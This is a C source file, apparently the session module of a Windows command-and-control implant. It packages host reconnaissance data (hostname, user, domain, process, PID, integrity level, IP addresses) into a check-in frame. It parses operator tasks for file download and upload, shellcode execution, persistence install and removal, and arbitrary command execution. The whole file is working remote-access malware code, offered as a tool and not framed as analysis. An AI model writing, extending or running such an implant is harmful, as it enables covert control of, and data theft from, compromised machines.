#include "session.h"

#include "protocol.h"
#include "config.h"

#include <windows.h>

#include <string.h>

static bool write_identity_text(wire_writer *writer, const char *value)
{
    return write_text8(writer, value, strlen(value));
}

bool session_build_checkin(const agent_identity *identity,
                                 uint8_t *frame,
                                 size_t frame_capacity,
                                 size_t *frame_length)
{
    uint8_t body[MAX_BODY];
    wire_writer writer;
    uint8_t index;
    bool success;

    writer_init(&writer, body, sizeof(body));
    success = write_bytes(&writer, PAYLOAD_UUID, UUID_SIZE) &&
              write_u32(&writer, identity->pid) &&
              write_u8(&writer, identity->integrity_level) &&
              write_u8(&writer, 1U) &&
              write_u8(&writer, identity->ip_count) &&
              write_u8(&writer, 0U) &&
              write_u32(&writer, identity->os_build) &&
              write_identity_text(&writer, identity->host) &&
              write_identity_text(&writer, identity->user) &&
              write_identity_text(&writer, identity->domain) &&
              write_identity_text(&writer, identity->process_name);
    for (index = 0U; success && index < identity->ip_count; ++index) {
        success = write_identity_text(&writer, identity->ips[index]);
    }
    if (success) {
        success = frame_encode(CHECKIN_REQUEST, body, writer.length,
                                     frame, frame_capacity, frame_length);
    }
    SecureZeroMemory(body, sizeof(body));
    return success;
}

bool session_parse_checkin(const uint8_t *frame_data,
                                 size_t frame_length,
                                 uint8_t callback_uuid[UUID_SIZE])
{
    wire_frame_view frame;
    wire_reader reader;
    uint8_t status = 0U;

    if (!frame_decode(frame_data, frame_length, &frame) ||
        frame.kind != CHECKIN_RESPONSE) {
        return false;
    }
    reader_init(&reader, frame.body, frame.body_length);
    return read_bytes(&reader, callback_uuid, UUID_SIZE) &&
           read_u8(&reader, &status) && status == 1U &&
           reader_done(&reader);
}

bool session_build_task_request(uint8_t *frame,
                                      size_t frame_capacity,
                                      size_t *frame_length)
{
    const uint8_t body[] = {(uint8_t)MAX_TASKS};
    return frame_encode(TASK_REQUEST, body, sizeof(body),
                              frame, frame_capacity, frame_length);
}

static bool read_task_filename(wire_reader *reader, agent_task *task)
{
    const uint8_t *filename;
    uint8_t length;

    if (!read_text8(reader, &filename, &length) || length == 0U) {
        return false;
    }
    memcpy(task->filename, filename, length);
    task->filename[length] = '\0';
    task->filename_length = length;
    return true;
}

static bool read_task_text16(wire_reader *reader,
                             char *output,
                             size_t capacity,
                             uint16_t *output_length)
{
    const uint8_t *value = NULL;
    uint16_t length = 0U;

    if (capacity == 0U || output_length == NULL ||
        !read_text16(reader, &value, &length) ||
        length >= capacity || (length != 0U && value == NULL) ||
        (length != 0U && memchr(value, 0, length) != NULL)) {
        return false;
    }
    if (length != 0U) {
        memcpy(output, value, length);
    }
    output[length] = '\0';
    *output_length = length;
    return true;
}

static bool parse_one_task(wire_reader *reader, agent_task *task)
{
    uint8_t command;

    ZeroMemory(task, sizeof(*task));
    if (!read_bytes(reader, task->uuid, UUID_SIZE) ||
        !read_u8(reader, &command) ||
        command < COMMAND_ENVIRONMENT_PROBE ||
        command > COMMAND_EXEC) {
        return false;
    }
    task->command = (command_id)command;
    switch (task->command) {
    case COMMAND_ENVIRONMENT_PROBE:
        break;
    case COMMAND_DOWNLOAD:
        if (!read_task_filename(reader, task)) {
            return false;
        }
        break;
    case COMMAND_UPLOAD:
        if (!read_bytes(reader, task->file_id, UUID_SIZE) ||
            !read_task_filename(reader, task) ||
            !read_u64(reader, &task->expected_size) ||
            !read_bytes(reader, task->expected_sha256,
                              SHA256_SIZE)) {
            return false;
        }
        break;
    case COMMAND_SHELLCODE_EXECUTE:
        if (!read_bytes(reader, task->file_id, UUID_SIZE) ||
            !read_u64(reader, &task->expected_size) ||
            !read_bytes(reader, task->expected_sha256,
                              SHA256_SIZE)) {
            return false;
        }
        break;
    case COMMAND_PERSIST:
        if (!read_u8(reader, &task->persist_action) ||
            (task->persist_action != PERSIST_INSTALL &&
             task->persist_action != PERSIST_REMOVE)) {
            return false;
        }
        break;
    case COMMAND_EXEC:
        {
            uint16_t timeout_seconds = 0U;
            if (!read_task_text16(reader, task->exec_program,
                                   sizeof(task->exec_program),
                                   &task->exec_program_length) ||
                task->exec_program_length == 0U ||
                !read_task_text16(reader, task->exec_flags,
                                   sizeof(task->exec_flags),
                                   &task->exec_flags_length) ||
                !read_task_text16(reader, task->exec_command,
                                   sizeof(task->exec_command),
                                   &task->exec_command_length) ||
                task->exec_command_length == 0U ||
                !read_u16(reader, &timeout_seconds) ||
                timeout_seconds == 0U ||
                timeout_seconds > EXEC_MAX_TIMEOUT ||
                !read_u32(reader, &task->exec_max_output_bytes) ||
                task->exec_max_output_bytes == 0U ||
                task->exec_max_output_bytes > EXEC_MAX_OUTPUT) {
                return false;
            }
            task->exec_timeout_seconds = timeout_seconds;
        }
        break;
    default:
        return false;
    }
    task->present = true;
    return true;
}

bool session_parse_task_response(const uint8_t *frame_data,
                                       size_t frame_length,
                                       agent_task *tasks,
                                       size_t max_tasks,
                                       size_t *task_count)
{
    wire_frame_view frame;
    wire_reader reader;
    uint8_t count;
    size_t index;

    if (tasks == NULL || task_count == NULL || max_tasks == 0U ||
        max_tasks > MAX_TASKS ||
        !frame_decode(frame_data, frame_length, &frame) ||
        frame.kind != TASK_RESPONSE) {
        return false;
    }
    reader_init(&reader, frame.body, frame.body_length);
    if (!read_u8(&reader, &count) || count > max_tasks) {
        return false;
    }
    ZeroMemory(tasks, max_tasks * sizeof(*tasks));
    for (index = 0U; index < count; ++index) {
        if (!parse_one_task(&reader, &tasks[index])) {
            return false;
        }
    }
    if (!reader_done(&reader)) {
        return false;
    }
    *task_count = count;
    return true;
}